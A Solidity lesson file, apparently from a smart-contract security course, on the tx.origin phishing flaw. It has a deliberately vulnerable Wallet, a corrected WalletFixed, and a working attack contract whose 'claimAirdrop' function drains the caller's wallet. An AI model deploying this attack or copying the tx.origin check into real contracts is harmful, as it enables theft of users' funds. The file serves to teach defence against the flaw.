// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 08 - Phishing with tx.origin
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/phishing-with-tx-origin/), MIT.
 *
 * WARNING: Wallet is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * BACKGROUND
 *   Alice -> ContractA -> ContractB
 *   Inside ContractB:  msg.sender == ContractA,  tx.origin == Alice
 *
 * THE BUG
 *   Wallet authorises with `tx.origin == owner`.
 *
 * THE ATTACK
 *   Trick the owner into calling ANY function on the attacker's contract
 *   (an "airdrop claim", a "free mint" ...). That contract then calls
 *   Wallet.transfer(). tx.origin is still the owner, so the check passes.
 *
 * THE FIX (WalletFixed)
 *   Authorise with msg.sender. Use tx.origin for nothing security-related.
 */
contract Wallet {
    address public owner;

    constructor() payable {
        owner = msg.sender;
    }

    function transfer(address payable _to, uint256 _amount) public {
        require(tx.origin == owner, "Not owner"); // BUG

        (bool sent,) = _to.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }
}

contract WalletFixed {
    address public owner;

    constructor() payable {
        owner = msg.sender;
    }

    function transfer(address payable _to, uint256 _amount) public {
        require(msg.sender == owner, "Not owner");

        (bool sent,) = _to.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }
}

interface IWallet {
    function transfer(address payable _to, uint256 _amount) external;
}

contract TxOriginAttack {
    address payable public immutable attacker;
    IWallet public immutable wallet;

    constructor(IWallet _wallet) {
        wallet = _wallet;
        attacker = payable(msg.sender);
    }

    /// @notice Looks harmless ("claim your airdrop!") but drains the caller's Wallet.
    function claimAirdrop() public {
        wallet.transfer(attacker, address(wallet).balance);
    }
}
